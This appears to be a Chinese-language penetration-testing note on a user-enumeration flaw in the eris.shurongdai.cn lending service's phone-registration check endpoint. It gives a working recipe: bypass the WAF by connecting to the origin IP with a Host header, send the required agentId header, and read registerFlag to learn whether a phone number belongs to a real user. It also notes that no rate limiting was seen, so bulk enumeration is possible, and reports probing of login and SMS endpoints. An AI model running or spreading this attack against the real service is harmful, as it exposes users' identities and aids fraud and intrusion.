# eris h5/v1/landing/check/register 手机号注册状态枚举 oracle

## 前置条件
- 源站直连可达：绕过前置 WAF/拦截层（域名解析节点 403/TLS eof 时，找其他 A 记录或源站 IP 直连 + Host 头）。
- 请求头必带 `agentId: 1000`（当前唯一在架渠道，缺渠道头/错误渠道会返回 10106/10019）。
- `Content-Type: application/json`，POST 请求。

## 复现请求
```bash
curl -sk --noproxy '*' https://103.41.0.227/h5/v1/landing/check/register \
  -H "Host: eris.shurongdai.cn" \
  -H "agentId: 1000" \
  -H "Content-Type: application/json" \
  -d '{"phone":"13912345678"}'
```

## 判据
- 已注册：`{"code":0,"message":"成功","data":{"registerFlag":1,"uid":<真实uid>},"success":true}`
- 未注册：`{"code":0,...,"data":{"registerFlag":0,"uid":<临时自增uid>},"success":true}`
  - 注意 registerFlag=0 时的 uid 是服务端按序列临时生成的（连续请求 uid 连续自增），**不是真实用户 uid**，只有 registerFlag=1 的 uid 才是真实注册用户 uid。
- `phone` 为空 → `10002`（必填校验）；参数名必须是 `phone`，用 `mobile` 会返回 10002 不被识别。
- 抽测 16 连发无 429/验证码，未观察到限频，可批量枚举。

## 失败常见原因
- 走了域名解析节点而非源站直连 → 被 WAF 拦（403/TLS 中断）。
- 漏 `agentId: 1000` 头或渠道号不对 → 10106/10019/10002。
- 参数名写成 mobile → 10002，接口不识别。
- 证否条件：若对已知未注册号码返回 0/10002 之外的错误（如 429 限频），则「可批量枚举」不成立。

## 关联链路状态（同期摸底）
- 完整登录链路被 10002 拦在 landing/login，无论参数组合/uid header 均无法过。
- 短信验证码接口 h5/v1/login/captcha/apply 返回 code:0 但 data:null，是否真实下发短信无法观测。
- 详见同域条目：shurongdai-eris-origin-waf-bypass-agentid-model（源站直连绕 WAF + agentId 三态判渠道）。